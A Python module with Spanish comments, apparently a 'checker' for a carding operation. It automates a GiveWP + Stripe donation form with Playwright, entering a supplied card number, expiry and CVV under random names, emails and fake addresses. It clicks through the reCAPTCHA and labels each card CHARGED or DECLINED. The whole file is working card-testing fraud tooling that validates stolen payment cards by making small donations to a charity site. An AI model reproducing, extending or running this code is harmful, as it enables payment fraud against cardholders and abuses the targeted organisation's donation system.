"""
Primera Dama — Checker
Flujo completo de 2 pasos para GiveWP + Stripe:
  Paso 1: monto → Credit Card → reCAPTCHA → Next/Siguiente
  Paso 2: datos de facturación + tarjeta (Stripe iframes) → Submit
"""
import time
from playwright.async_api import async_playwright, TimeoutError as PWTimeout

from .config import (
    STRIPE_CHECKOUT_URL, DEFAULT_AMOUNT,
    TIMEOUT_PAGE_LOAD, TIMEOUT_NEXT_BTN, TIMEOUT_STEP2, TIMEOUT_PAY_BTN,
    WAIT_AFTER_LOAD, WAIT_AFTER_CC_CLICK, WAIT_AFTER_RECAPTCHA,
    WAIT_AFTER_NEXT, WAIT_AFTER_FILL, WAIT_AFTER_CLICK,
    BROWSER_HEADLESS, BROWSER_USER_AGENT, BROWSER_LOCALE, BROWSER_VIEWPORT,
    SEL_AMOUNT, SEL_CREDIT_CARD_TAB,
    SEL_RECAPTCHA_IFRAME, SEL_RECAPTCHA_CHECKBOX,
    SEL_NEXT_BTN, SEL_SUBMIT_BTN,
    SEL_EMAIL_FORM, SEL_FIRST_NAME, SEL_LAST_NAME,
    SEL_ADDRESS, SEL_CITY, SEL_STATE, SEL_ZIP, SEL_COUNTRY, SEL_CARDHOLDER,
    SEL_CARD_NUMBER, SEL_EXPIRY, SEL_CVC,
)
from .helpers import (
    random_email, random_name, format_month, format_year,
    expiry_for_form, get_fake_address,
)
from .response_parser import parse_result


async def _try_fill(frame_or_page, selectors: list, value: str,
                    use_type=False, delay=50) -> bool:
    """Intenta llenar el primer selector que encuentre."""
    for sel in selectors:
        try:
            el = await frame_or_page.query_selector(sel)
            if el:
                await el.click()
                if use_type:
                    await el.type(value, delay=delay)
                else:
                    await el.fill(value)
                return True
        except Exception:
            continue
    return False


async def _click_recaptcha(page) -> bool:
    """
    Intenta hacer clic en el checkbox del reCAPTCHA.
    Retorna True si lo intentó, False si no encontró el iframe.
    En headless el reCAPTCHA puede bloquearse, pero lo intentamos.
    """
    try:
        await page.wait_for_selector(SEL_RECAPTCHA_IFRAME, timeout=8_000)
        frame_locator = page.frame_locator(SEL_RECAPTCHA_IFRAME)
        await frame_locator.locator(SEL_RECAPTCHA_CHECKBOX).click(timeout=5_000)
        await page.wait_for_timeout(WAIT_AFTER_RECAPTCHA)
        return True
    except Exception:
        return False


async def _fill_card_in_iframes(page, ccn: str, expiry: str, cvv: str) -> bool:
    """Busca los iframes de Stripe Elements y llena los campos de tarjeta."""
    for frame in page.frames:
        url = frame.url or ""
        if "stripe" not in url and "js.stripe.com" not in url:
            continue
        try:
            card_el = await frame.wait_for_selector(
                ", ".join(SEL_CARD_NUMBER), timeout=4_000
            )
            if not card_el:
                continue
            await card_el.click()
            await card_el.type(ccn, delay=50)
            await _try_fill(frame, SEL_EXPIRY, expiry, use_type=True)
            await _try_fill(frame, SEL_CVC,    cvv,    use_type=True)
            return True
        except Exception:
            continue
    return False


async def primera_dama_check(ccn: str, mes: str, anio: str, cvv: str,
                              country_name: str = "United States",
                              monto: float = DEFAULT_AMOUNT) -> dict:
    """
    Punto de entrada del checker Primera Dama.

    Parámetros:
        ccn          : número de tarjeta
        mes          : mes  ("03" o "3")
        anio         : año  ("2030" o "30")
        cvv          : código de seguridad
        country_name : país del BIN (para datos de dirección)
        monto        : monto de donación (default $25)

    Retorna:
        {"status": "CHARGED"|"DECLINED"|"ERROR", "response": str, "took": int}
    """
    inicio = time.time()
    result = {"status": "DECLINED", "response": "Unknown error", "took": 0}

    email  = random_email()
    nombre = random_name()
    parts  = nombre.split(" ")
    first_name = parts[0]
    last_name  = parts[1] if len(parts) > 1 else "Smith"

    mes    = format_month(mes)
    anio   = format_year(anio)
    expiry = expiry_for_form(mes, anio)

    addr   = get_fake_address(country_name)

    async with async_playwright() as p:
        browser = await p.chromium.launch(headless=BROWSER_HEADLESS)
        ctx = await browser.new_context(
            user_agent=BROWSER_USER_AGENT,
            locale=BROWSER_LOCALE,
            viewport=BROWSER_VIEWPORT,
        )
        page = await ctx.new_page()

        try:
            # ══════════════════════════════════════════════════════
            # PASO 1 — Monto, método de pago, reCAPTCHA, Next
            # ══════════════════════════════════════════════════════
            await page.goto(STRIPE_CHECKOUT_URL,
                            wait_until="domcontentloaded",
                            timeout=TIMEOUT_PAGE_LOAD)
            await page.wait_for_timeout(WAIT_AFTER_LOAD)

            # 1a. Monto personalizado (campo $00.00)
            await _try_fill(page, SEL_AMOUNT, str(int(monto)))
            await page.wait_for_timeout(500)

            # 1b. Seleccionar Credit Card
            try:
                cc_tab = await page.wait_for_selector(
                    ", ".join(SEL_CREDIT_CARD_TAB), timeout=6_000
                )
                await cc_tab.click()
                await page.wait_for_timeout(WAIT_AFTER_CC_CLICK)
            except PWTimeout:
                pass

            # 1c. Clic en reCAPTCHA (intentar — puede pasar en headless si la IP no está bloqueada)
            await _click_recaptcha(page)

            # 1d. Clic en "Next / Siguiente"
            try:
                next_btn = await page.wait_for_selector(SEL_NEXT_BTN,
                                                        timeout=TIMEOUT_NEXT_BTN)
                await next_btn.scroll_into_view_if_needed()
                await next_btn.click()
                await page.wait_for_timeout(WAIT_AFTER_NEXT)
            except PWTimeout:
                try:
                    await page.screenshot(path="/tmp/pd_error_next.png", full_page=True)
                except Exception:
                    pass
                result["response"] = "Next button not found (reCAPTCHA puede haber bloqueado)"
                result["took"] = round(time.time() - inicio)
                return result

            # ══════════════════════════════════════════════════════
            # PASO 2 — Formulario de facturación + tarjeta
            # ══════════════════════════════════════════════════════

            # Esperar que aparezca el formulario (campo de email)
            try:
                await page.wait_for_selector(
                    ", ".join(SEL_EMAIL_FORM), timeout=TIMEOUT_STEP2
                )
            except PWTimeout:
                try:
                    await page.screenshot(path="/tmp/pd_error_paso2.png", full_page=True)
                except Exception:
                    pass
                result["response"] = "Step 2 form did not load"
                result["took"] = round(time.time() - inicio)
                return result

            # 2a. Datos personales
            await _try_fill(page, SEL_EMAIL_FORM, email)
            await _try_fill(page, SEL_FIRST_NAME, first_name)
            await _try_fill(page, SEL_LAST_NAME,  last_name)
            await _try_fill(page, SEL_ADDRESS,    addr["address"])
            await _try_fill(page, SEL_CITY,       addr["city"])
            await _try_fill(page, SEL_STATE,      addr["state"])
            await _try_fill(page, SEL_ZIP,        addr["zip"])

            # 2b. País (dropdown select)
            try:
                country_el = await page.query_selector(", ".join(SEL_COUNTRY))
                if country_el:
                    await country_el.select_option(label=country_name)
            except Exception:
                pass

            # 2c. Campos de tarjeta (dentro de iframes Stripe)
            filled = await _fill_card_in_iframes(page, ccn, expiry, cvv)
            if not filled:
                # Fallback: campos directos sin iframe
                await _try_fill(page, SEL_CARD_NUMBER, ccn,    use_type=True)
                await _try_fill(page, SEL_EXPIRY,      expiry, use_type=True)
                await _try_fill(page, SEL_CVC,         cvv,    use_type=True)

            # 2d. Cardholder Name
            await _try_fill(page, SEL_CARDHOLDER, nombre)
            await page.wait_for_timeout(WAIT_AFTER_FILL)

            # 2e. Clic en Submit
            try:
                submit_btn = await page.wait_for_selector(
                    SEL_SUBMIT_BTN, timeout=TIMEOUT_PAY_BTN
                )
                await submit_btn.scroll_into_view_if_needed()
                await submit_btn.click()
            except PWTimeout:
                try:
                    await page.screenshot(path="/tmp/pd_error_submit.png", full_page=True)
                except Exception:
                    pass
                result["response"] = "Submit button not found"
                result["took"] = round(time.time() - inicio)
                return result

            # ══════════════════════════════════════════════════════
            # PASO 3 — Esperar respuesta de Stripe
            # ══════════════════════════════════════════════════════
            await page.wait_for_timeout(WAIT_AFTER_CLICK)
            content   = await page.content()
            final_url = page.url
            result.update(parse_result(content, final_url))

        except Exception as e:
            result["status"] = "ERROR"
            err_msg = str(e)
            if "Call log:" in err_msg:
                err_msg = err_msg.split("Call log:")[0].strip()
            if "===========" in err_msg:
                err_msg = err_msg.split("===========")[0].strip()
            result["response"] = err_msg[:120]
            try:
                await page.screenshot(path="/tmp/pd_error_general.png", full_page=True)
            except Exception:
                pass
        finally:
            await browser.close()

    result["took"] = round(time.time() - inicio)
    return result
